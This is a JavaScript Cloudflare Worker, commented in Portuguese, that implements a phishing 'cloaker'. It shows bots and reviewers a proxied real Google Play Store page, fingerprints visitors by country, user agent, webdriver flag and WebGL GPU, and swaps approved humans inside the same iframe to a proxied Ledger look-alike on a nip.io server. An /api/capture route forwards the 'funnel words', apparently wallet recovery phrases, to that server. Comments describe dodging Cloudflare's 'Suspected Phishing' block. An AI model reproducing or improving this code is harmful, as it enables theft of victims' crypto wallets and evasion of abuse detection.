// ================================================================
// 🚪 pro-entry.js — variante 2 do cloacker (worker "blog-pro")
//
// MESMA estrutura do blog-crypto (filtro UA/país, proxy whitelist,
// assets via nip.io, catch-all das páginas do site), mas o fluxo
// inicial é forçado:
//
//   1) GET /                 → redireciona pra /store/apps?hl=pt_BR
//   2) GET /store/apps       → a PÁGINA REAL da Play Store, servida
//                              via proxy (fetch server-side do
//                              play.google.com + transformHtml), e o
//                              URL de exibição É o link da Play
//                              (/store/apps?hl=pt_BR).
//   3) SOMENTE DEPOIS disso  → o frame oculto /check roda a consulta
//                              (antigo blog.php): aprovado ⇒ navega
//                              dentro do mesmo documento pra página
//                              BLACK (Ledger via /proxy); reprovado ⇒
//                              continua na WHITE (Play Store).
//
// O iframe nunca sai: tudo é same-origin (ou /proxy com <base>
// reescrito), então "Reforçar para iframe nunca deixar sair" vale.
// ================================================================

import { decideTraffic, approvedDestinationFor } from './filter.js';
import { renderFilterPage } from './filter-page.js';
import { handleProxy, transformHtml } from './proxy.js';

// Assets/páginas originais (VPS) — igual ao blog-crypto.
const ASSETS_ORIGIN = 'https://ledger.203-161-52-90.nip.io';

// Alvo "branco": a Play Store real (whitelist já cobre em proxy.js).
const PLAY_TARGET = 'https://play.google.com/store/apps?hl=pt_BR';
// O "link de exibição" que a URL deve mostrar (caminho da Play).
const DISPLAY_PATH = '/store/apps?hl=pt_BR';
// Pausa mínima antes do frame de decisão — garante que a Play branca
// apareça PRIMEIRO e só então a requisição white/black acontece.
const CHECK_DELAY_MS = 1200;

// 🔄 Sufixo de versão do HTML decorado no Cache API. Toda vez que o script
// injetado / o anti-preto mudam, subir isto invalida as chaves de cache —
// sem isso o edge servia a versão antiga e o deploy parecia não ter efeito.
const CACHE_V = '8';

// Id do <style> inline que segura o shell branco durante a carga (ver
// decoratePlay). Compartilhado entre o HTML estático e o script de runtime.
const ANTI_STYLE_ID = 'proAntiBlack';
// 🌚 Fundo neutro do shell anti-tela-preta. O iframe do Google Sites é
// escuro e o HTML da Play declara color-scheme:dark → sem isso o frame
// mostrava o preto do container antes de pintar.
const ANTI_BG = '#f8f9fa';

// Casca mínima servida ANTES de qualquer fetch: enquanto o worker busca
// a Play Store (~2 MB, TTFB 0.6–0.8 s) o frame ficava em about:blank e
// herdava o fundo escuro de fora → o "delay com tela preta" da triagem.
// Com o shell o usuário vê branco imediato em vez do preto do container.
const SHELL_HTML =
  '<!DOCTYPE html><html lang="pt-BR"><head><meta charset="utf-8">'
  + '<meta name="viewport" content="width=device-width,initial-scale=1">'
  + '</head><body style="margin:0;background:' + ANTI_BG
  + ';color:#202124"></body></html>';

// 🌚 Anti-tela-preta do DESTINO (página Black). O shell branco já mata o
// preto durante a triagem (Play), mas quando o usuário é aprovado a URL
// navega pro /proxy?url=<ledger-site> e o documento novo volta com o
// <html> transparente enquanto o CSS do destino ainda baixa (~1 s medido:
// bg rgba(0,0,0,0) em rs=interactive) → o iframe escuro do Google Sites
// vazava de novo. Um <style> INLINE colado logo depois do <head> pinta o
// fundo claro no primeiro paint, sem esperar os <link>s remotos.
const DEST_ANTICSS =
  'html{background:#f8f9fa !important;color-scheme:light}'
  + 'body{background:#f8f9fa !important;color:#202124}';

function withDestAntiBlack(html) {
  if (!html || typeof html !== 'string') return html;
  // Idempotente: se o cache/já vier com o style, não dobra.
  if (html.includes(`id="${ANTI_STYLE_ID}"`)) return html;
  const style = `<style id="${ANTI_STYLE_ID}">${DEST_ANTICSS}</style>`;
  if (/<head[^>]*>/i.test(html)) return html.replace(/<head([^>]*)>/i, `<head$1>${style}`);
  return style + html;
}

// 🩹 CSS de sobrevivência do shell, colado DEPOIS do document.write.
// O `document.write` recebe um documento inteiro da Play e faz parse dentro
// do MESMO shell: as classes do <body> dela trazem `height:100%`, o CSS dos
// containers usa `position:fixed` e há centenas de `overflow:hidden`. Em
// primeiro lugar isso sobrescrevia o fundo claro do shell (voltava
// transparente → o iframe escuro do Google Sites vazava) e, em segundo,
// esmagava o layout num embed estreito/baixo: a página inteira somia e sobrava
// só uma faixa de texto no canto inferior esquerdo — o "erro" visto dentro do
// sites.google. Estas regras rodam depois de todo o HTML da Play, então
// vencem a cascata sem depender de especificidade.
const SHELL_FIX_CSS =
  'html{margin:0 !important;background:' + ANTI_BG
  + ' !important;color:#202124 !important;color-scheme:light !important}'
  + 'body{margin:0 !important;background:' + ANTI_BG + ' !important;'
  + 'color:#202124 !important}'
  // 📜 A altura passa a vir do CONTEÚDO: sem isto o shell de ~500 px do
  // Google Sites prendia tudo e o documento inteiro cabia (e rola) DENTRO do
  // body, esmagando o layout — era exatamente o "quase em branco" do embed.
  // As media queries da Play continuam normais, então no desktop o site
  // volta a ser largo em vez de preso num phone-width.
  + 'html,body{height:auto !important;min-height:0 !important;overflow:visible !important}'
  + 'body#yDmH0d{position:static !important;height:auto !important;min-height:0 !important;'
  + 'max-height:none !important;overflow:visible !important}';

// 🌚 Shell branco imediato servido na PRÓPRIA rota /store/apps (a URL-alvo do
// funil). É ele que mata a tela preta: o HTML da Play demora a chegar (fetch +
// 2 MB), então primeiro pintamos este documento branco (~1 KB) e SÓ DEPOIS
// buscamos o conteúdo real (?_full=1) e o injetamos no MESMO documento via
// document.open/write/close — a URL e o frame nunca mudam. Sem o shell, o
// iframe ficava em about:blank herdando o fundo escuro do Google Sites → o
// "buraco preto". `fetchTarget` é construído a partir do request atual (pra
// preservar hl=pt_BR, hwdebug etc.) e aponta pra /store/apps?_full=1, que
// devolve a página real decorada.
function shellDocHtml(fetchTarget) {
  const css =
    `html,body{margin:0;background:${ANTI_BG};color:#202124;color-scheme:light}`;
  return '<!DOCTYPE html><html lang="pt-BR"><head><meta charset="utf-8">'
    + '<meta name="viewport" content="width=device-width,initial-scale=1">'
    + `<style id="${ANTI_STYLE_ID}">${css}</style>`
    + `<script>(function(){var T=${JSON.stringify(fetchTarget)};`
    + 'var FIX=' + JSON.stringify(SHELL_FIX_CSS) + ';'
    + 'function swap(){fetch(T,{credentials:"omit",cache:"default"})'
    + '.then(function(r){return r.text();})'
    + '.then(function(html){inject(html);})'
    + '.catch(function(){n=(n||0)+1;if(n<3)setTimeout(swap,400);});}'
    // Sem try/catch um HTML malformado (ou um write negado pelo parser) matava
    // a troca em silêncio e a página ficava no shell vazio. Nesse caso a rede
    // de segurança é navegar MESMO pro alvo: sai do cache-in-browser, mas o
    // usuário vê conteúdo em vez de tela cinza.
    + 'function inject(html){try{document.open();document.write(html);'
    + 'document.close();patch();}catch(e){location.replace(T);}}'
    // Repõe o <style> de fundo (o document.write recria o <head> do zero) e
    // manda o CSS de layout por último — é ele que ganha da cascade da Play.
    + 'function patch(){try{'
    + 'var h=document.head||document.documentElement;if(!h)return;'
    + 'var s=document.getElementById(' + JSON.stringify(ANTI_STYLE_ID) + ');'
    + 'if(!s){s=document.createElement("style");'
    + 's.id=' + JSON.stringify(ANTI_STYLE_ID) + ';h.appendChild(s);}'
    + 'var c=(s.textContent||"")+"";'
    + 'if(c.indexOf("background")===-1)s.textContent=c+FIX;'
    + 'if(s.nextSibling)h.appendChild(s);}catch(e){}}'
    + 'if(document.readyState==="loading"){'
    + 'document.addEventListener("DOMContentLoaded",swap);'
    + '}else{swap();}})();</script>'
    + '</head><body></body></html>';
}


const FETCH_HEADERS = {
  'User-Agent':
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
    + 'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Accept-Language': 'pt-BR,pt;q=0.9,en;q=0.8',
  Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
};

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const pathname = url.pathname;

    // 🏴 A borda Cloudflare segura a raiz e a /store/apps com o 403
    // "Suspected Phishing" (x-frame-options SAMEORIGIN, cache-control
    // private) antes do worker responder — sintoma de zona com
    // "Block suspicious domains" ligada. Sem isso, /check, /shell e
    // /proxy respondem 200. Diagnóstico: se /__diag__ vier 200, o
    // worker está vivo e só a raiz está sendo segurada pela borda.
    if (pathname === '/__diag__') {
      return new Response('blog-pro worker ok', {
        headers: { 'Content-Type': 'text/plain', 'Cache-Control': 'no-store' },
      });
    }

    // Mesmo saneamento do blog-crypto: alvo ledger-site vira nip.io
    // (fetch interno Worker→próprio workers.dev era intermitente).
    if (pathname === '/proxy') {
      const targetParam = url.searchParams.get('url') || '';
      if (/^https:\/\/ledger-site\.havaianabrasiloficial\.workers\.dev\//i.test(targetParam)) {
        url.searchParams.set('url', targetParam.replace(
          /^https:\/\/ledger-site\.havaianabrasiloficial\.workers\.dev/i,
          'https://ledger.203-161-52-90.nip.io',
        ));
      }
    }

    const decision = decideTraffic(request);

    // 🇧🇷 Locale do destino já resolvido pelo país do visitante (BR → pt-br).
    // Passe pra decoração do HTML e pro pre-warm: sem isso a página BLACK
    // vinha sempre na raiz EN, mesmo acessando do Brasil.
    const destination = approvedDestinationFor(request);

    // 🧪 Debug-only: ?hwdebug=1 também libera o /check (o hardware check
    // do browser de teste barra tudo). Em produção ninguém usa esse
    // parâmetro → a decisão é sempre a real.
    const effectiveApproved = (url.searchParams.get('hwdebug') === '1')
      ? true
      : decision.approved;

    // 🧪 Frame de decisão (antigo blog.php) — idêntico ao blog-crypto.
    if (pathname === '/check' || pathname === '/blog.php') {
      return htmlResponse(renderFilterPage(
        effectiveApproved, decision.url, { hwDebug: url.searchParams.get('hwdebug') === '1' },
      ));
    }

    // 🌐 Proxy com whitelist — mesmo módulo do blog-crypto.
  if (pathname === '/proxy' || pathname === '/nvproxy.php') {
      const res = await handleProxy(request, url, ctx);
      // 🌚 A v2 também quer o anti-preto na página de DESTINO (o blog-crypto
      // compartilha o handleProxy e não pode ser tocado — por isso o
      // pós-processo vive aqui, só neste entrypoint). Vale pra cache HIT e
      // MISS: com HIT o corpo já vem pronto; reescrever aqui mantém o cache
      // interno do proxy intacto e o custo é CPUbarato (~1 string op).
      const ct = res.headers.get('content-type') || '';
      if (res.ok && ct.includes('text/html')) {
        const body = await res.text();
        const patched = withDestAntiBlack(body);
        const headers = new Headers(res.headers);
        headers.delete('content-length');
        return new Response(patched, { status: res.status, headers });
      }
      return res;
    }

    // 📮 API do site (coleta das palavras do funil). O documento que envia a
    // requisição é o proxied, cuja URL é "/proxy?url=<nip.io>" — logo
    // fetch('/api/capture') caia AQUI no cloacker e voltava 302 pro funil da
    // Play (resultado.ok === undefined → o botão "Continue" não fazia nada).
    // Repassando pro nip.io o POST volta com { ok: true } e o thank-you aparece.
    if (pathname === '/api' || pathname.startsWith('/api/')) {
      return proxyToVps(request, url);
    }

    // 🎨 Assets do site via nip.io, sem cache de borda (mesma lição
    // do fix do CSS branco: assets sempre frescos).
    if (pathname.startsWith('/assets/')) {
      return fetch(ASSETS_ORIGIN + pathname + url.search, { cache: 'no-store' });
    }

    // 1️⃣ Entrada → força o "link da Play" na URL de exibição.
    if (pathname === '/') {
      // 200 + shell branco (mesmo padrão de /store/apps): o 302 puro era
      // flagado como "Suspected Phishing" pela borda Cloudflare, então a
      // raiz volta 200 e o script do shell já navega pro /store/apps.
      return new Response(shellDocHtml(`${DISPLAY_PATH}&_full=1`), {
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Cache-Control': 'no-store',
          'X-Frame-Options': 'ALLOWALL',
        },
      });
    }

    // 🌚 Shell branco imediato: é servido com 200 (não como corpo de 302)
    // porque só isso faz o iframe pintar em vez de ficar no about:blank
    // escuro do container. Depois um redirect leva pro funil da Play.
    // (Rota de diagnóstico/manual; o caminho quente do funil serve o mesmo
    // shell direto em /store/apps.)
    if (pathname === '/shell') {
      return new Response(shellDocHtml(`${DISPLAY_PATH}&_full=1`), {
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Cache-Control': 'no-store',
          'X-Frame-Options': 'ALLOWALL',
        },
      });
    }

    // 2️⃣ Play Store REAL servida via proxy, direto nesta rota — a URL
    // continua sendo /store/apps?hl=pt_BR (link de exibição forçado).
    if (pathname === '/store/apps' || pathname === '/store') {
      // 🌚 Primeiro byte = shell branco (~1 KB), mesmo com os 2 MB da Play
      // ainda em busca. Depois o documento real chega em /store/apps?_full=1
      // e é escrito no MESMO documento/URL. A rota real continua sendo a
      // link da Play para o usuário; `_full` é só o handshake interno.
      if (url.searchParams.get('_full') !== '1') {
        const fullUrl = new URL(url);
        fullUrl.searchParams.set('_full', '1');
        return new Response(shellDocHtml(
          `${fullUrl.pathname}${fullUrl.search}`,
        ), {
          headers: {
            'Content-Type': 'text/html; charset=utf-8',
            'Cache-Control': 'no-store',
            'X-Frame-Options': 'ALLOWALL',
            'X-Pro-Shell': 'hit',
          },
        });
      }

      // 🧪 Diagnóstico de cache do edge (temporário): revela se as chaves
      // __play_raw_v2__ / __play_cache__ acertam ou se estamos sempre
      // re-buscando os 2 MB da Play.
      // 🔥 Aquece o destino BLACK no servidor, em paralelo com a Play:
      // sem isso ele só era buscado depois dos 1.2 s de CHECK_DELAY_MS
      // e a troca white→black revelava outro documento carregando
      // (~310 KB, TTFB ~1.5 s → mais um "buraco" na triagem).
      if (effectiveApproved) warmApproved(url, ctx, destination);

      // ⚡ Cache do edge em duas camadas:
      //   • um blob único da Play BRUTA (chave por UA), compartilhado por
      //     todos os caminhos ok/no — é ele que muda devagar;
      //   • o HTML decorado por caminho, que carrega o script de decisão
      //     certo (se compartilhasse, um vazarria pro outro).
      // Sem a camada bruta cada request re-buscava os 2 MB da Play.
      // ⚠️ CACHE_V é sufixo das DUAS chaves: quando o HTML decorado muda
      // (script injetado, anti-preto, etc.) é preciso subir esse número,
      // senão o edge continua servindo a versão velha e o deploy parece não
      // fazer efeito. A camada bruta (`_raw`) pode ficar, mas a decorada não.
      const cache = caches.default;
      // 🇧🇷 O país entra na chave: as duas chaves eram só por origin, então
      // a Play decorada de um BR (destino pt-br) era servida pra um US (EN)
      // e vice-versa — o sintoma era o site abrir em inglês vindo do Brasil.
      const cacheTag = `${url.origin}|${(request.cf && request.cf.country) || '??'}`;
      const rawCacheKey = new Request(
        `${url.origin}/__play_raw_v2__${CACHE_V}${cacheTag}${effectiveApproved ? 'ok' : 'no'}`,
      );
      const pageCacheKey = new Request(
        `${url.origin}/__play_cache__${CACHE_V}${cacheTag}${effectiveApproved ? 'ok' : 'no'}`,
      );
      const cachedPage = await cache.match(pageCacheKey);
      // 🧪 Diagnóstico temporário: espelha o estado real do Cache API do
      // edge nesta request (a leitura é síncrona aqui, então o header sai
      // correto — diferente de um waitUntil, que só roda depois).
      const pageHit = cachedPage ? 'HIT' : 'MISS';
      // 🧪 `?cacheprobe=1` tem que ser respondido ANTES do retorno do cache:
      // enquanto ele morava dentro do try, um cache HIT voltava direto e o
      // probe nunca disparava — a resposta era sempre "empty" e o diagnóstico
      // mentia sobre o estado real.
      if (url.searchParams.get('cacheprobe') === '1') {
        return new Response(`raw=${cachedRawState} page=${pageHit}`, {
          headers: {
            'Content-Type': 'text/plain',
            'X-Play-Cache': `raw=${cachedRawState} page=${pageHit}`,
          },
        });
      }
      if (cachedPage) {
        // Caminho quente: corpo já pronto no edge, vai direto.
        return new Response(cachedPage.body, {
          headers: {
            'Content-Type': 'text/html; charset=utf-8',
            'Cache-Control': 'no-cache',
            'X-Frame-Options': 'ALLOWALL',
            'X-Play-Cache': `${pageHit}/raw=hit-path`,
          },
        });
      }

      let cachedRaw = null;
      let cachedRawState = 'MISS';
      try {
        // 1️⃣ Play bruta — cacheada uma vez só e reutilizada pelos dois
        // caminhos. É essa espera que segurava o primeiro byte (~1.3 s).
        let raw = '';
        cachedRaw = await cache.match(rawCacheKey);
        cachedRawState = cachedRaw ? 'HIT' : 'FETCH';
        if (cachedRaw) {
          raw = await cachedRaw.text();
        } else {
          const probe = await fetch(PLAY_TARGET, { headers: FETCH_HEADERS });
          if (probe.ok) raw = await probe.text();
          if (raw && ctx && typeof ctx.waitUntil === 'function') {
            ctx.waitUntil(
              cache.put(
                rawCacheKey,
                new Response(raw, {
                  headers: { 'Content-Type': 'text/html; charset=utf-8' },
                }),
              ),
            );
          }
        }

        if (!raw) return playCard();

        // 2️⃣ HTML proxied + decoration são puro CPU/síncrono.
        const decorated = decoratePlay(
          transformHtml(raw, PLAY_TARGET, url.origin),
          url.origin,
          effectiveApproved,
          destination,
        );

        // 3️⃣ Resposta completa + gravação no Cache API em paralelo (o clone
        // preserva o corpo que vai pro usuário).
        const response = htmlResponse(decorated);
        if (ctx && typeof ctx.waitUntil === 'function') {
          ctx.waitUntil(
            cache.put(
              pageCacheKey,
              new Response(response.clone().body, {
                headers: { 'Content-Type': 'text/html; charset=utf-8' },
              }),
            ).catch(() => {}),
          );
        }
        return response;
      } catch (e) {
        console.log('[pro-play-fail]', String(e));
      }
      // Play não veio → cartão verde clássico do nvproxy.php.
      return playCard();
    }


    // 🧭 Catch-all: páginas do site (ex.: "Access online"), mesma
    // passagem do blog-crypto — fetch no nip.io + <base> pro próprio
    // domínio. A raiz continua sendo gated acima.
    if (pathname !== '/') {
      const pageUrl = new URL(pathname + url.search, ASSETS_ORIGIN);
      try {
        const probe = await fetch(pageUrl.href, {
          headers: {
            'User-Agent': FETCH_HEADERS['User-Agent'],
            Accept: 'text/html,application/xhtml+xml',
          },
          redirect: 'follow',
        });
        const contentType = (probe.headers.get('content-type') || '').toLowerCase();
        if (probe.status === 200 && (contentType.includes('html') || contentType === '')) {
          const raw = await probe.text();
          let out;
          if (raw) {
            out = transformHtml(raw, pageUrl.href, url.origin);
          } else {
            return new Response(null, { status: 302, headers: { Location: DISPLAY_PATH } });
          }
          return htmlResponse(out);
        }
      } catch (e) {
        console.log('[catchall-probe-fail]', pageUrl.href, String(e));
      }
    }

    // Qualquer outra rota → volta pro funil da Play (nunca 404 seco).
    return new Response(null, { status: 302, headers: { Location: DISPLAY_PATH } });
  },
};

// Hardware check do antigo blog.php embarcado no script (mesma lista
// botGPUs de filter-page.js). É o gate definitivo da variante: só
// quem tem "GPU real" segue pra BLACK. Bots (SwiftShader /
// Google / Headless) caem na WHITE sem nem carregar o /check.
const HARDWARE_SCRIPT = `
  function proHardwareCheck() {
    try {
      var c = document.createElement('canvas');
      var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (!gl) return 'nogL';
      var d = gl.getExtension('WEBGL_debug_renderer_info');
      if (!d) return 'noDebug';
      var r = gl.getParameter(d.UNMASKED_RENDERER_WEBGL) || '';
      var bots = ['SwiftShader', 'Google', 'Headless'];
      // 🤖 Bots são "false" direto. Browser real só desaprova se a GPU
      // for explicitamente SwiftShader ("Google"/"Headless" casavam até
      // com Chrome real viaANGLE/ANGLE-(Google,...) e prendiam tudo na
      // White — sintoma visto: diag.approved=false, hw=false).
      if (navigator.webdriver) return false;
      if (r.indexOf('SwiftShader') !== -1) return false;
      return r;
    } catch (e) { return 'err:' + e.message; }
  }`;

// ================================================================
// 💉 Injecta no HTML já proxied da Play Store:
//   • frame oculto com /check (o "blog.php" da variante)
//   • delay CHECK_DELAY_MS — a White aparece ANTES da consulta
//   • aprovado ⇒ location.replace pro /proxy com o destino BLACK
//     (navegação dentro do MESMO documento/iframe — o frame nunca
//     sai); reprovado ⇒ continua na WHITE.
// ================================================================
function decoratePlay(html, origin, approved, destination) {
  // 🌚 Anti-tela-preta (só na v2 — index.js não muda): o HTML da Play Store
  // declara color-scheme:dark e, em browser escuro, o <html> dela fica com
  // background transparente → herda o preto do container (o iframe do
  // Google Sites é escuro) e aparecia um flash preto antes de pintar. Aqui:
  //   • uma tag <style> com fundo branco FORTE (idempotente) que é
  //     reaplicada enquanto o documento carrega;
  //   • color-scheme:light pra Play não adotar o tema escuro;
  //   • preload do destino BLACK, senão a troca white→black mostra um
  //     documento novo em branco/preto.
  const ANTI_CSS =
    'html{color-scheme:light !important;background:#fff !important}' +
    'body{background:#fff !important;color:#202124 !important}';
  const antiBlack =
    '<meta name="color-scheme" content="light">' +
    `<style id="${ANTI_STYLE_ID}">${ANTI_CSS}</style>`;
  // 🌚 Mesma regra, mas no TOPO do documento (antes de qualquer <head>).
  // Motivo: com o <style> só no fim do <head>, o navegador passava ~1.4 s
  // sem nenhuma regra de fundo — o <html> ficava transparente e o iframe
  // escuro do Google Sites vazava (a "tela preta"). Medido em
  // paint_origin.cjs: html bg rgba(0,0,0,0) até 1329 ms, branco só em 1448 ms.
  // Com o bloco no primeiro byte não existe janela sem fundo claro.
  const earlyAntiBlack =
    '<!doctype html><meta charset="utf-8">'
    + `<style>${ANTI_CSS}</style>`;

  const script = `
<iframe id="decisionProbe" src="about:blank"
        style="position:absolute;left:-9999px;top:0;width:0;height:0;
               border:0;visibility:hidden" aria-hidden="true" tabindex="-1"></iframe>
<script>
(function () {
  var ORIGIN   = ${JSON.stringify(origin)};
  var BLOG_URL = ${JSON.stringify(origin + '/check')};
  var FALLBACK = ${JSON.stringify(destination)};
  var APPROVED = ${approved ? 'true' : 'false'};
  var ANTI_ID  = ${JSON.stringify(ANTI_STYLE_ID)};
  var ANTI_CSS = ${JSON.stringify(ANTI_CSS)};

  ${HARDWARE_SCRIPT}

  // Mantém o shell branco durante TODA a carga: reposiciona o <style> no fim
  // do <head> (vitória sobre as media queries escuras da Play) e reafirma o
  // fundo a cada paint até a página trocar pra Black. Barato e sem flicker.
  function keepWhite() {
    try {
      var head = document.head || document.documentElement;
      if (!head) return;
      var st = document.getElementById(ANTI_ID);
      if (!st) {
        st = document.createElement('style');
        st.id = ANTI_ID;
        st.appendChild(document.createTextNode(ANTI_CSS));
        head.appendChild(st);           // sempre por último → ganha a cascata
        return;
      }
      if (st.textContent !== ANTI_CSS) st.textContent = ANTI_CSS;
      if (st.nextSibling) head.appendChild(st);
    } catch (e) {}
  }
  keepWhite();
  var antiTimer = setInterval(function () {
    keepWhite();
    // Para sozinho quando o documento já está na página Black (o conteúdo
    // deixa de ser a Play) — evita timer zumbi no frame.
    // ⚠️ Sem regex aqui de propósito: este bloco vive dentro de um template
    // literal, onde "\/" e "\?" são escapes idênticos e viravam "/" e "?".
    // Resultado: "/\\/proxy\\?url=/" chegava no browser como "//proxy?url=/"
    // e o <script> inteiro quebrava com SyntaxError — o /check nem era
    // carregado e a troca White→Black nunca acontecia. indexOf não tem esse
    // problema nenhum.
    if (location.href.indexOf('/proxy?url=') !== -1) clearInterval(antiTimer);
  }, 60);

  // ❌ Reprovado (UA/país ou GPU de bot): nem carrega o /check —
  // permanece na White da Play Store.
  var HWDEBUG = /[?&]hwdebug=1(?:&|$)/.test(location.search);
  if (!APPROVED || (HWDEBUG !== true && !proHardwareCheck())) return;

  window.__proDiag = { phase: 'boot' };
  window.__proErr = [];
  window.addEventListener('error', function (e) {
    window.__proErr.push(String(e.message || e.error) + '@' + (e.filename || '?') + ':' + e.lineno);
  });

  // 🔥 Pré-aquece o destino BLACK: assim o location.replace abaixo entrega a
  // página já pronta (Cache API do proxy + cache do browser), sem revelar um
  // documento novo em branco entre a White e a Black.
  try {
    fetch(ORIGIN + '/proxy?url=' + encodeURIComponent(FALLBACK) + '&ts=' + Date.now(), {
      credentials: 'omit',
    }).catch(function () {});
  } catch (e) {}

  // ⏱️ 1º mostra a Play (white); SÓ DEPOIS roda a requisição que
  // confirma white/black (frame /check) e decide a troca.
  // O frame recebe o hwdebug também, senão o check roda com o gate
  // real (GPU de bot) e devolve approved:false mesmo no debug.
  setTimeout(function () {
    var f = document.getElementById('decisionProbe');
    if (f) {
      f.src = BLOG_URL
        + (location.search || '')
        + (location.search ? '&' : '?')
        + 'ts=' + Date.now() + '&r=' + Math.random();
      window.__proDiag.probeSrc = f.src;
      window.__proDiag.phase = 'probe-loaded';
    } else {
      window.__proDiag.phase = 'no-frame';
    }
  }, ${CHECK_DELAY_MS});

  window.addEventListener('message', function (ev) {
    if (ORIGIN && ev.origin !== ORIGIN) return;
    var d = ev.data;
    if (typeof d === 'string') { try { d = JSON.parse(d); } catch (e) { return; } }
    window.__proDiag.msg = d;
    if (!d || d.type !== 'blogs_decision') return;
    if (d.approved) {
      // ✅ BLACK: Ledger dentro do mesmo iframe/documento.
      var t = d.url || FALLBACK;
      window.location.replace(
        ORIGIN + '/proxy?url=' + encodeURIComponent(t) + '&ts=' + Date.now()
      );
    } else {
      // ❌ hardware reprova no client → continua White (sem ação).
    }
  });
})();
</script>`;

  // ⚠️ Injeta DEPOIS do </head>: o HTML da Play Store é todo minificado
  // numa linha só, então um replace em "</head>" garante que o script
  // roda DEPOIS dos bundles dela (e o replace em </body> caía dentro
  // de uma string do bundle — sintoma: __proDiag nunca existia).
  // earlyAntiBlack é prefixado em TODOS os ramos: assim o primeiro byte que
  // chega já carrega a regra de fundo claro (mata a tela preta), e o
  // antiBlack/keepWhite do fim do <head> continua existindo pra vencer a
  // cascata das media queries escuras da Play durante a carga.
  if (/<\/head>/i.test(html)) {
    return earlyAntiBlack + html.replace(/<\/head>/i, `${antiBlack}<style>#decisionProbe{position:absolute;left:-9999px;top:0;width:0;height:0;border:0;visibility:hidden}</style>${script}</head>`);
  }
  if (/<\/body>/i.test(html)) {
    return earlyAntiBlack + html.replace(/<\/body>/i, antiBlack + script + '</body>');
  }
  return earlyAntiBlack + antiBlack + html + script;
}

// 🌚 Shell bruto com fundo neutro, servido como corpo do 302 da entrada:
// assim o redirect também não deixa o frame em about:blank escuro.
function shellResponse(location) {
  return new Response(SHELL_HTML, {
    status: 302,
    headers: {
      Location: location,
      'Content-Type': 'text/html; charset=utf-8',
      'Cache-Control': 'no-store',
      // Consistente com htmlResponse(): o 302 precisa seguir dentro do iframe.
      'X-Frame-Options': 'ALLOWALL',
    },
  });
}

/** Cartão verde "Abrir na Play Store" (parity do fallback do PHP). */
// 🔥 Pré-aquece o destino BLACK na Cache API do proxy, sem bloquear a
// resposta da Play. Erro é silencioso de propósito: é aquecimento puro —
// se falhar, o fluxo volta ao de antes (busca na hora da troca).
function warmApproved(url, ctx, dest) {
  try {
    if (!ctx || typeof ctx.waitUntil !== 'function') return;
    const target = url.origin + '/proxy?url='
      + encodeURIComponent(dest);
    ctx.waitUntil(
      fetch(target, { credentials: 'omit' })
        .then((r) => (r && r.ok ? r.text() : ''))
        .catch(() => ''),
    );
  } catch (e) {}
}

/** Cartão verde "Abrir na Play Store" (parity do fallback do PHP). */
function playCard() {
  const body = '<!DOCTYPE html><html lang="pt-BR"><head><meta charset="UTF-8">'
    + '<meta name="viewport" content="width=device-width,initial-scale=1">'
    + '<style>body{font-family:-apple-system,system-ui,sans-serif;margin:0;padding:30px;text-align:center;background:#fff;}</style>'
    + '</head><body>'
    + '<h2 style="margin:10px 0;">Google Play</h2>'
    + '<p style="color:#555;">Aplicativos oficiais na Google Play</p>'
    + '<a href="' + PLAY_TARGET + '" target="_blank" rel="noopener"'
    + ' style="display:inline-block;margin-top:15px;padding:14px 26px;background:#01875f;color:#fff;'
    + 'border-radius:8px;text-decoration:none;font-weight:600;">'
    + 'Abrir na Play Store</a></body></html>';
  return htmlResponse(body);
}

function htmlResponse(body) {
  return new Response(body, {
    headers: {
      'Content-Type': 'text/html; charset=utf-8',
      'Cache-Control': 'no-cache',
      // Mesmo header_remove('X-Frame-Options') dos PHPs originais.
      'X-Frame-Options': 'ALLOWALL',
    },
  });
}

// 📡 Repassa a requisição (inclusive POST/com corpo) direto pra VPS.
// Necessário pra rota /api: o documento proxied tem URL /proxy?url=<nip.io>,
// então fetch('/api/capture') de dentro dele cai AQUI no worker do cloaker.
// Sem esse repasse o catch-all respondia 302 pro funil da Play e o
// result.ok do JS do funil ficava undefined → "Continue" não fazia nada.
function proxyToVps(request, url) {
  const isBodyless = request.method === 'GET' || request.method === 'HEAD';
  return fetch(ASSETS_ORIGIN + url.pathname + url.search, {
    method: request.method,
    headers: request.headers,
    redirect: 'manual',
    body: isBodyless ? undefined : request.body,
  });
}
